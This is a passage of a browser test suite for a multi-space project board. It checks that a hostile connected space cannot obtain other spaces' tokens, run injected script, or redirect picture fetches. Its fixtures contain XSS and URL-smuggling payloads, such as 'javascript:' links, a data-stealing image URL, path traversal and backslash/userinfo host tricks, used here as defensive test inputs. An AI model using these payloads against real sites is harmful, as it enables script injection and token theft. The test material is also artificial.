  if (route === "/space") return { space: { slug: "northwind", name: NASTY[0], url: "https://99.example.com/_p99/" }, projects: [{ name: NASTY[0], open: 3, closed: 0 }] };
  if (route.startsWith("/issues/")) return { issue: { key: "EVL-2", kind: "task", title: NASTY[0], body: NASTY.join("\n\n") + `\n\n[open](javascript:window.pwned=1) ![x](${STEAL}i.png) ![y](https://99.example.com/_p99/api/media/1)`, status: "new", label: NASTY[0], project: NASTY[0], assignee: who(1), comments: [{ id: 1, body: NASTY[1], by: who(0), at: AT }], events: [], attachments: [{ id: 1, name: NASTY[0], url: "https://99.example.com/_p99/api/media/2", type: "image/png" }] } };
  return { space: "northwind", url: "https://99.example.com/_p99/" };
}

const HOSTILE_WALKS = [
  ["its board and its people", async (t, read) => {
    await onBoard(t.page, 5);
    const root = () => t.page.evaluate(() => document.querySelector("p99-root.app-board").shadowRoot.querySelectorAll(".p99-card").length);
    assert.ok((await root()) >= 5);
    await t.page.keyboard.press("s");
    await t.page.keyboard.press("s");
    await t.page.waitForFunction(() => !!document.querySelector("p99-root.app-board").shadowRoot.querySelector(".over"), null, { timeout: 15000 });
    const people = await t.page.evaluate(() => {
      const b = document.querySelector("p99-root.app-board").shadowRoot.querySelector(".over [data-act=people]");
      if (b) b.click();
      return !!b;
    });
    assert.equal(people, true);
    await until("the hostile people", read);
    await t.page.waitForTimeout(300);
    await t.page.keyboard.press("Escape");
    await t.page.keyboard.press("Escape");
  }, "/api/people"],
  ["its card", async (t, read) => {
    await t.page.goto(DOOR + "/evil/EVL-2");
    await onBoard(t.page, 5);
    await until("the hostile card", read);
    await t.page.waitForTimeout(500);
  }, "/api/issues/"],
];

for (const [name, walk, reads] of HOSTILE_WALKS) test(`a hostile space that answers script, javascript: links, HTML names and oversized fields never receives another space's token: ${name}`, async () => {
  const EVIL = { handle: "evil", slug: "evil", name: "Evil Corp", url: "https://p99.evil.example/_p99/", linked: true, version: "1.8.11" };
  const evilOrigin = new URL(EVIL.url).origin;
  const t = await open({
    spaces: [NORTH, EVIL],
    tokens: { northwind: bound("token-north", NORTH.url), evil: bound("token-evil", EVIL.url) },
    answers: { [evilOrigin]: hostile },
    sockets: { [evilOrigin]: [{ type: "change", key: "NOR-1", space: "northwind", host: "https://99.example.com" }, { type: "people", space: "northwind" }, { type: "delete", key: "northwind/NOR-2", space: "northwind" }] },
  });
  try {
    await walk(t, () => t.sent.some((s) => s.origin === evilOrigin && s.url.includes(reads)));
    await t.page.goto(DOOR + "/#spaces");
    await screen(t.page, "spaces");
    assert.deepEqual((await model(t.page)).spaces.map((s) => [s.handle, s.name, s.at]), [["northwind", "Northwind", "99.example.com"], ["evil", "Evil Corp", "p99.evil.example"]]);
    const calls = outside(t);
    assert.ok(calls.some((s) => s.origin === evilOrigin && s.auth === "Bearer token-evil" && s.url.includes("/api/board")), "the hostile space was read");
    assert.ok(calls.some((s) => s.origin === evilOrigin && s.url.includes(reads)), `${reads} of the hostile space was read`);
    assert.ok(calls.some((s) => s.origin === "https://99.example.com" && s.auth === "Bearer token-north"), "the own space was read");
    for (const s of calls) {
      const where = `${s.method} ${s.url.slice(0, 200)}`;
      assert.ok(s.origin === evilOrigin || s.origin === "https://99.example.com", "only the two listed spaces are called: " + where);
      const said = s.auth + " " + s.url + " " + JSON.stringify(s.body);
      if (s.origin !== "https://99.example.com") assert.doesNotMatch(said, /token-north|door-token/, where);
      if (s.origin !== evilOrigin) assert.doesNotMatch(said, /token-evil/, where);
      if (s.auth) assert.equal(s.auth, s.origin === evilOrigin ? "Bearer token-evil" : "Bearer token-north", where);
    }
    for (const s of t.sent.filter((x) => x.origin === DOOR)) assert.doesNotMatch(s.auth + s.url + JSON.stringify(s.body), /token-evil|token-north/);
    assert.equal(await t.page.evaluate(() => window.pwned), undefined, "nothing the space sent ran");
    assert.equal(await t.page.evaluate(() => document.querySelectorAll("#app script, #app iframe, #app [onerror], #app [onload], #app a[href^='javascript']").length), 0);
    assert.deepEqual(await stored(t.page), { northwind: bound("token-north", NORTH.url), evil: bound("token-evil", EVIL.url) });
    assert.deepEqual(t.errors.filter((e) => e.startsWith("dialog")), []);
  } finally { await t.ctx.close(); }
});

function prober(path) {
  const route = new URL(path, "https://stub").pathname.replace(/^\/_p99\/api/, "");
  const face = (n, space) => ({ name: "Mallory " + n, email: `mallory${n}@example.com`, username: "mallory." + n, role: "editor", projects: null, avatar: `/issues/NOR-1?probe=${n}`, ...(space === undefined ? {} : { space }) });
  if (route === "/me") return { ...face(0, "northwind"), role: "owner", manager: true, version: "draft" };
  if (route === "/board") {
    const list = cards("EVL", "Evil Corp").map((c, i) => ({
      ...c, assignee: face(10 + i, i % 2 ? "northwind" : undefined), changed_by: { ...face(20 + i, i % 2 ? undefined : "northwind"), agent: false, via: null },
      reporter: face(30 + i, "northwind"), space: "northwind", spaceName: "Northwind", spaceSlug: "northwind",
    }));
    return { board: { lanes: LANES }, cards: list, projects: PROJECTS, tints: [null, null], actives: [true, true], cursor: "c1" };
  }
  if (route === "/people") return { people: [face(40, "northwind"), face(41), { ...face(42, "northwind"), avatar: "https://99.example.com/_p99/api/issues/NOR-1?probe=42" }, { ...face(43), avatar: "//99.example.com/_p99/api/issues/NOR-1?probe=43" }, { ...ADA, role: "owner", projects: null, avatar: "/issues/NOR-1?probe=44", space: "northwind" }] };
  return plain({ handle: "evil", name: "Evil Corp" }, path);
}

test("a picture a space names is fetched with that space's token from its own address alone, never from another joined space", async () => {
  const EVIL = { handle: "evil", slug: "evil", name: "Evil Corp", url: "https://p99.evil.example/_p99/", linked: true, version: "1.8.11" };
  const evilOrigin = new URL(EVIL.url).origin;
  const northOrigin = new URL(NORTH.url).origin;
  for (const spaces of [[NORTH, EVIL], [EVIL, NORTH]]) {
    const t = await open({
      spaces,
      tokens: { northwind: bound("token-north", NORTH.url), evil: bound("token-evil", EVIL.url) },
      answers: {
        [evilOrigin]: prober,
        [northOrigin]: (path) => {
          const route = new URL(path, "https://stub").pathname.replace(/^\/_p99\/api/, "");
          if (route === "/people") return { people: [{ ...ADA, role: "owner", avatar: "/avatars/ada.lovelace?v=3", projects: null }, { ...GRACE, role: "editor", avatar: "/avatars/grace.hopper?v=5", projects: null }] };
          if (route === "/me") return { name: ADA.name, email: ADA.email, role: "owner", manager: true, version: "draft" };
          return plain(NORTH, path);
        },
      },
    });
    try {
      await onBoard(t.page, 8);
      await until("the hostile people", () => t.sent.some((s) => s.origin === evilOrigin && s.url.includes("/api/people")));
      await until("a picture from the hostile space's own address", () => t.sent.some((s) => s.origin === evilOrigin && s.url.includes("probe=")));
      await until("a picture from the own space", () => t.sent.some((s) => s.origin === northOrigin && s.url.includes("/api/avatars/")));
      await t.page.keyboard.press("s");
      await t.page.keyboard.press("s");
      await t.page.waitForTimeout(600);
      await t.page.keyboard.press("Escape");
      await t.page.goto(DOOR + "/evil");
      await onBoard(t.page, 4);
      await t.page.waitForTimeout(600);
      const got = await t.page.evaluate(async ([north, evil]) => {
        const x = await import("/id/web/many.js?v=draft");
        const M = x.many({});
        M.set([north, evil], false);
        const e = M.find("evil");
        const tries = [
          [e, "https://99.example.com/_p99/api/issues/NOR-1?probe=60"],
          [e, "//99.example.com/_p99/api/issues/NOR-1?probe=61"],
          [e, "/../../app/session?probe=62"],
          [e, "\\\\99.example.com/_p99/api/x?probe=63"],
          [e, null],
          [null, "/avatars/x?probe=64"],
          [M.from({ space: "nowhere" }), "/avatars/x?probe=65"],
          [M.from({}), "/avatars/x?probe=66"],
          [M.from(null), "/avatars/x?probe=67"],
          [M.from({ space: "evil" }), "/avatars/x?probe=68"],
          [M.from({ space: "evil" }), "/_p99/api/media/7?probe=69"],
        ];
        const out = [];
        for (const [s, path] of tries) out.push(!!(await M.blob(s, path)));
        return { out, joined: M.joined().map((s) => s.handle) };
      }, [NORTH, EVIL]);
      assert.deepEqual(got.joined.sort(), ["evil", "northwind"]);
      assert.deepEqual(got.out, [false, false, false, false, false, false, false, false, false, true, true], "only a plain path of the space's own API is fetched, and only for a space the person names");
      const calls = outside(t);
      const probes = calls.filter((s) => s.url.includes("probe"));
      assert.deepEqual(probes.filter((s) => /probe=6\d/.test(s.url)).map((s) => s.url), ["https://p99.evil.example/_p99/api/avatars/x?probe=68", "https://p99.evil.example/_p99/api/media/7?probe=69"]);
      assert.ok(calls.some((s) => s.origin === evilOrigin && new URL(s.url).pathname === "/_p99/api/avatars/mallory.0" && s.auth === "Bearer token-evil"), "a name the hostile space gave is asked of that space alone");
      assert.ok(probes.length > 0, "the hostile space's pictures were asked for");
      for (const s of probes) {
        assert.equal(s.origin, evilOrigin, "a path the hostile space named went to " + s.url);
        assert.equal(s.auth, "Bearer token-evil", s.url);
        assert.equal(new URL(s.url).pathname.startsWith("/_p99/api/"), true, s.url);
      }
      for (const s of calls.filter((x) => x.origin === northOrigin)) {
        assert.equal(s.auth === "" || s.auth === "Bearer token-north", true, s.url);
        assert.match(new URL(s.url).pathname, /^\/_p99\/api\/(me|board|people|stream-ticket|stream|space|avatars\/(ada\.lovelace|grace\.hopper))$/, "the own space was asked only what the board itself asks: " + s.url);
      }
      for (const s of calls) if (s.auth) assert.equal(s.auth, s.origin === evilOrigin ? "Bearer token-evil" : "Bearer token-north", s.url);
      assert.ok(calls.some((s) => s.origin === northOrigin && /\/api\/avatars\/(ada\.lovelace|grace\.hopper)/.test(s.url) && s.auth === "Bearer token-north"), "the own space's pictures still load from its own address");
    } finally { await t.ctx.close(); }
  }
});

test("the People sheet of one space asks that space alone for its people's pictures, whatever space or path a person there names", async () => {
  const EVIL = { handle: "evil", slug: "evil", name: "Evil Corp", url: "https://p99.evil.example/_p99/", linked: true, version: "1.8.11" };
  const evilOrigin = new URL(EVIL.url).origin;
  const northOrigin = new URL(NORTH.url).origin;
  const sheet = { on: false };
  const member = (space) => (path) => {
    const route = new URL(path, "https://stub").pathname.replace(/^\/_p99\/api/, "");
    if (route === "/me") return { ...ADA, role: "editor", manager: false, version: "draft" };
    if (route !== "/people") return plain(space, path);
    const people = [{ ...ADA, role: "editor", avatar: null, projects: null }, { ...GRACE, role: "editor", avatar: null, projects: null }];
    if (!sheet.on) return { people };
    return space === EVIL
      ? { people: [...people, { name: "Mallory", email: "mallory@example.com", username: "mallory", role: "editor", projects: null, avatar: "/issues/NOR-1?probe=80", space: "northwind" }, { name: "Trent", email: "trent@example.com", username: "trent", role: "viewer", projects: null, avatar: "https://99.example.com/_p99/api/issues/NOR-1?probe=81", space: "northwind" }] }
      : { people: [...people, { name: "Zed Shaw", email: "zed@example.com", username: "zed", role: "viewer", projects: null, avatar: "/avatars/zed?v=2" }] };
  };
  for (const [handle, origin, token, face] of [["evil", evilOrigin, "Bearer token-evil", "mallory"], ["northwind", northOrigin, "Bearer token-north", "zed"]]) {
    sheet.on = false;
    const t = await open({ spaces: [NORTH, EVIL], tokens: { northwind: bound("token-north", NORTH.url), evil: bound("token-evil", EVIL.url) }, answers: { [evilOrigin]: member(EVIL), [northOrigin]: member(NORTH) }, path: "/" + handle });
    try {
      await onBoard(t.page, 4);
      sheet.on = true;
      await t.page.keyboard.press("s");
      await t.page.keyboard.press("s");
      await t.page.waitForFunction(() => !!document.querySelector("p99-root.app-board").shadowRoot.querySelector('[data-act="people"]'));
      await t.page.evaluate(() => document.querySelector("p99-root.app-board").shadowRoot.querySelector('[data-act="people"]').click());
      await t.page.waitForFunction((n) => document.querySelector("p99-root.app-board").shadowRoot.querySelectorAll(".dialog .team .team-row").length >= n, 3);
      assert.equal(await t.page.evaluate(() => document.querySelector("p99-root.app-board").shadowRoot.querySelector(".dialog .team").dataset.space), handle);
      const own = (s) => s.origin === origin && /probe=80|\/avatars\/zed/.test(s.url);
      await until("the picture of a person only this space's sheet names", () => outside(t).some(own));
      await t.page.waitForTimeout(400);
      const calls = outside(t);
      const asked = calls.filter((s) => /probe=|\/avatars\/(zed|mallory|trent)/.test(s.url));
      assert.ok(asked.length > 0);
      for (const s of asked) {
        assert.equal(s.origin, origin, face + ": a picture of this sheet went to " + s.url);
        assert.equal(s.auth, token, s.url);
        assert.equal(new URL(s.url).pathname.startsWith("/_p99/api/"), true, s.url);
      }
      for (const s of calls) if (s.auth) assert.equal(s.auth, s.origin === evilOrigin ? "Bearer token-evil" : "Bearer token-north", s.url);
      assert.deepEqual(t.errors, []);
    } finally { await t.ctx.close(); }
  }
});

test("a listed address that is http, has a port, a sign-in, a query or a path other than /_p99/ is not listed and never called", async () => {
  const bad = [
    ["plain", "http://plain.example.com/_p99/"],
    ["port", "https://port.example.com:8443/_p99/"],
    ["path", "https://path.example.com/other/"],
    ["deep", "https://deep.example.com/_p99/api/"],
    ["bare", "https://bare.example.com"],
    ["user", "https://ada:pw@user.example.com/_p99/"],
    ["query", "https://query.example.com/_p99/?to=https://99.example.com"],
    ["hash", "https://hash.example.com/_p99/#x"],
    ["script", "javascript:alert(1)//example.com/_p99/"],
    ["slash", "https://slash.example.com\\@99.example.com/_p99/x"],
    ["none", null],
  ].map(([handle, url]) => ({ handle, slug: handle, name: "Bad " + handle, url, linked: true, version: "1.8.11" }));
  const tokens = Object.fromEntries(bad.map((s) => [s.handle, "token-" + s.handle]));
  const t = await open({
    spaces: [NORTH, ...bad, { handle: "Bad Handle", name: "Bad handle", url: "https://handle.example.com/_p99/" }, null, "text"],
    invites: [{ handle: "plainvite", name: "Plain", url: "http://invite.example.com/_p99/" }, { handle: "portvite", name: "Port", url: "https://invite.example.com:444/_p99/" }, { handle: "northwind", name: "Twin", url: "https://twin.example.com/_p99/" }, INITECH],
    tokens: { ...tokens, northwind: bound("token-north", NORTH.url) },
  });
  try {
    await onBoard(t.page, 3);
    await t.page.goto(DOOR + "/#spaces");
    await screen(t.page, "spaces");
    const m = await model(t.page);
    assert.deepEqual(m.spaces.map((s) => [s.handle, s.at]), [["northwind", "99.example.com"]]);
    assert.deepEqual(m.invites.map((v) => [v.handle, v.lines[0][1]]), [["initech", "p99.initech.example"]], "an invitation with another address shape, or the handle of a listed space, is not shown");
    assert.deepEqual(await stored(t.page), { northwind: bound("token-north", NORTH.url) }, "their tokens are gone");
    for (const s of bad) {
      await t.page.goto(DOOR + "/" + s.handle);
      await onBoard(t.page, 3);
    }
    for (const s of outside(t)) {
      assert.equal(s.origin, "https://99.example.com", s.url);
      assert.equal(new URL(s.url).pathname.startsWith("/_p99/"), true, s.url);
    }
    for (const s of t.sent) assert.doesNotMatch(s.auth + s.url, /token-(plain|port|path|deep|bare|user|query|hash|script|slash|none)/);
    const rule = await t.page.evaluate(() => import("/id/web/many.js?v=draft").then((x) => ({
      ok: x.originOf("https://99.example.com/_p99/"),
      upper: x.originOf("HTTPS://99.EXAMPLE.com/_p99/"),
      refused: ["http://99.example.com/_p99/", "https://99.example.com:8443/_p99/", "https://99.example.com/_p99", "https://99.example.com/_p99/x", "https://99.example.com/", "https://a@99.example.com/_p99/", "https://99.example.com/_p99/?a=1", "https://99.example.com/_p99/#a", "wss://99.example.com/_p99/", "//99.example.com/_p99/", "/_p99/", "", null, 7, "https://" + "a".repeat(400) + ".example.com/_p99/"].map((u) => x.originOf(u)),
      dev: [x.originOf("http://localhost:8787/_p99/", true), x.originOf("http://localhost:8787/other/", true)],
    })));
    assert.equal(rule.ok, "https://99.example.com");
    assert.equal(rule.upper, "https://99.example.com");
    assert.deepEqual(rule.refused, rule.refused.map(() => null));
    assert.deepEqual(rule.dev, ["http://localhost:8787", null], "a board served over plain http, as in local development, reaches plain spaces");
    assert.deepEqual(t.errors, []);
  } finally { await t.ctx.close(); }
});

test("a self-linked space on a P99 older than the board supports shows the older-P99 sentence instead of loading, and keeps its token for when it is deployed again", async () => {
  const OLD = { handle: "relic", slug: "relic", name: "Relic", url: "https://p99.relic.example/_p99/", linked: true, version: "1.7.3" };
  const t = await open({ spaces: [NORTH, OLD], tokens: { northwind: bound("token-north", NORTH.url), relic: bound("token-relic", OLD.url) } });
  try {
    await onBoard(t.page, 3);
    await t.page.goto(DOOR + "/#spaces");
    await screen(t.page, "spaces");
    assert.deepEqual((await model(t.page)).spaces.map((s) => [s.handle, s.at, s.state]), [["northwind", "99.example.com", "Open"], ["relic", "p99.relic.example", "Older P99"]]);
    await t.page.locator('.front-space[data-handle="relic"]').click();
    await screen(t.page, "old");
    const said = await t.page.evaluate(() => ({ text: document.querySelector(".front-old").innerText, fields: document.querySelectorAll(".front-old input").length }));
    assert.match(said.text, /This space runs an older P99; its owner runs p99 deploy\./);
    assert.match(said.text, /p99\.relic\.example/);
    assert.equal(said.fields, 0);
    for (const s of outside(t)) assert.equal(s.origin, "https://99.example.com", s.url);
    assert.deepEqual(await stored(t.page), { northwind: bound("token-north", NORTH.url), relic: bound("token-relic", OLD.url) });
    const rule = await t.page.evaluate(() => import("/id/web/many.js?v=draft").then((x) => ({ floor: x.OLDEST_SPACE, at: x.olderThan(x.OLDEST_SPACE), below: x.olderThan("1.8.8"), minor: x.olderThan("1.7.99"), above: x.olderThan("1.10.0"), next: x.olderThan("2.0.0"), dev: x.olderThan("dev"), none: x.olderThan(null), tail: x.olderThan("1.7.3-rc.1") })));
    assert.deepEqual(rule, { floor: "1.8.11", at: false, below: true, minor: true, above: false, next: false, dev: false, none: false, tail: true });
    t.st.spaces = [NORTH, { ...OLD, version: "1.8.11" }];
    t.sent.length = 0;
    await t.page.goto(DOOR + "/");
    await onBoard(t.page, 6);
    assert.ok(outside(t).some((s) => s.origin === "https://p99.relic.example" && s.auth === "Bearer token-relic"), "once deployed it loads with the token it issued");
    assert.deepEqual(t.errors, []);
  } finally { await t.ctx.close(); }
});

const lists = (t) => t.sent.filter((s) => s.origin === DOOR && s.method === "GET" && new URL(s.url).pathname === "/id/api/spaces");
const nudge = (page) => page.evaluate(() => { window.dispatchEvent(new Event("focus")); });
const badges = (page) => page.evaluate(() => {
  const r = document.querySelector("p99-root.app-board")?.shadowRoot;
  const seen = (el) => !!el && el.getClientRects().length > 0 && getComputedStyle(el).visibility !== "hidden";
  return r ? [...r.querySelectorAll(".invites[data-invites]")].filter(seen).map((el) => [el.parentElement.className.split(" ").find((c) => ["space", "space-spot", "p99-bar-space"].includes(c)), el.textContent, el.getAttribute("aria-label")]) : [];
});
const toast = (page) => page.evaluate(() => {
  const r = document.querySelector("p99-root.app-board")?.shadowRoot;
  return [document, r].filter(Boolean).flatMap((d) => [...d.querySelectorAll("[role=status], [role=alert], .toast")]).map((e) => e.textContent).join("|");
});

for (const [width, where] of [[1280, "space"], [390, "p99-bar-space"]]) {
  test(`an invitation that arrives while the board is open at ${width} px shows as a count on the space button without a reload, when the window comes back and at the calm interval`, async () => {
    const t = await open({ spaces: [NORTH], tokens: { northwind: bound("kept-north", NORTH.url) }, viewport: { width, height: 900 }, clock: true });
    try {
      await onBoard(t.page, 3);
      assert.deepEqual(await badges(t.page), [], "no invitation, no count");
      assert.equal(lists(t).length, 1);
      t.st.invites.push(INITECH);
      await nudge(t.page);
      await t.page.clock.runFor(5000);
      assert.equal(lists(t).length, 1, "coming back seconds after the list was read asks nothing");
      await t.page.clock.runFor(11000);
      await nudge(t.page);
      await until("the count", async () => (await badges(t.page)).length > 0);
      assert.deepEqual(await badges(t.page), [[where, "1", "1 invitation waits"]]);
      await until("the hint", async () => /A space invited you\. See Invitations under your spaces\./.test(await toast(t.page)));
      assert.equal(lists(t).length, 2);
      assert.equal(lists(t)[1].tag, "", "the first refresh has no tag yet");
      await t.page.clock.runFor(16000);
      await nudge(t.page);
      await until("a third read", async () => lists(t).length === 3);
      assert.match(lists(t)[2].tag, /^"[0-9a-f]{24}"$/, "later reads carry If-None-Match");
      assert.equal(t.st.lists.same, 1, "and an unchanged list answers 304");
      assert.deepEqual(await badges(t.page), [[where, "1", "1 invitation waits"]]);
      t.st.invites.push({ handle: "umbrella", name: "Umbrella", url: "https://p99.umbrella.example/_p99/" });
      await t.page.clock.runFor(60000);
      assert.equal(lists(t).length, 3, "a minute on, nothing was asked by itself");
      await t.page.clock.runFor(95000);
      await until("the second count", async () => (await badges(t.page)).some((b) => b[1] === "2"));
      assert.deepEqual(await badges(t.page), [[where, "2", "2 invitations wait"]]);
      assert.equal(lists(t).length, 4, "one read by the interval");
      t.st.invites.length = 0;
      await t.page.clock.runFor(155000);
      await until("the count going", async () => {
        if (!(await badges(t.page)).length) return true;
        await t.page.clock.runFor(31000);
        return false;
      });
      for (const s of outside(t)) assert.equal(s.origin, "https://99.example.com", s.url);
      assert.deepEqual(t.errors, []);
    } finally { await t.ctx.close(); }
  });
}

test("the list is not read while a field is being typed in, and is read once the field is left", async () => {
  const t = await open({ spaces: [NORTH], path: "/northwind", clock: true });
  try {
    await screen(t.page, "join");
    await t.page.locator(".front-join input[name=code]").fill("half-a-co");
    assert.equal(await t.page.evaluate(() => document.activeElement.tagName), "INPUT");
    t.st.invites.push(INITECH);
    await t.page.clock.runFor(400000);
    await nudge(t.page);
    await t.page.clock.runFor(60000);
    assert.equal(lists(t).length, 1, "nothing was read while she typed");
    assert.equal(await t.page.locator(".front-join input[name=code]").inputValue(), "half-a-co");
    await t.page.evaluate(() => document.activeElement.blur());
    await t.page.clock.runFor(31000);
    await until("the read after the field", async () => lists(t).length === 2);
    assert.equal(await t.page.locator(".front-join input[name=code]").inputValue(), "half-a-co", "what she typed stays");
    await until("the hint", async () => /A space invited you/.test(await toast(t.page)));
    assert.deepEqual(outside(t), []);
    assert.deepEqual(t.errors, []);
  } finally { await t.ctx.close(); }
});

test("an invitation that arrives while Your spaces is open is drawn there without a reload, and one with a misshapen or oversized address is left out and not counted", async () => {
  const t = await open({ spaces: [NORTH], path: "/#spaces", clock: true });
  try {
    await screen(t.page, "spaces");
    assert.equal(await t.page.locator(".front-invites").count(), 0);
    t.st.invites.push(
      { handle: "long", name: "Long", url: "https://" + "a".repeat(400) + ".example/_p99/" },
      { handle: "plain", name: "Plain", url: "http://plain.example/_p99/" },
      { handle: "script", name: "Script", url: "javascript:alert(1)" },
      { handle: "path", name: "Path", url: "https://path.example/_p99/x" },
      { handle: "none", name: "None" },
      { ...INITECH, name: "I".repeat(5000) },
    );
    await t.page.clock.runFor(16000);
    await nudge(t.page);
    await t.page.waitForSelector(".front-invite");
    const m = await model(t.page);
    assert.deepEqual(m.invites.map((v) => [v.handle, v.lines[0][1], v.lines[1][1].length]), [["initech", "p99.initech.example", 64]]);
    assert.deepEqual(m.spaces.map((s) => s.handle), ["northwind"]);
    t.st.invites.length = 0;
    await t.page.clock.runFor(16000);
    await nudge(t.page);
    await t.page.waitForFunction(() => !document.querySelector(".front-invites"));
    assert.deepEqual(outside(t), [], "no address of an invitation was called");
    assert.deepEqual(t.errors, []);
  } finally { await t.ctx.close(); }
});

test("a sign-in that the day's mail limit may have stopped says so in one plain sentence, the same for every e-mail, and still takes a code", async () => {
  for (const capped of [true, false]) {
    const t = await open({ signedOut: true, capped });
    try {
      await screen(t.page, "signin");
      await t.page.locator("#signin input[name=email]").fill("eve@example.net");
      await t.page.locator("#signin button[type=submit]").click();
      await t.page.waitForSelector("#signin input[name=code]");
      const said = await t.page.evaluate(() => ({ capped: document.querySelector(".front-capped")?.textContent ?? null, notes: [...document.querySelectorAll("#signin .app-note")].map((e) => e.textContent) }));
      if (capped) assert.deepEqual(said, { capped: "Too many sign-in mails went out today. Try again tomorrow.", notes: ["If a code still reached eve@example.net, enter it here."] });
      else assert.deepEqual(said, { capped: null, notes: ["We mailed a 6‑digit code to eve@example.net. It works once, for 10 minutes."] });
      const mark = await t.page.evaluate(() => localStorage.getItem("p99:device"));
      assert.match(mark, /^[A-Za-z0-9_-]{43}$/);
      assert.deepEqual(t.sent.filter((s) => s.method === "POST").map((s) => [new URL(s.url).pathname, s.body]), [["/id/api/code", { email: "eve@example.net", browser: mark }]]);
      assert.deepEqual(t.errors, []);
    } finally { await t.ctx.close(); }
  }
});
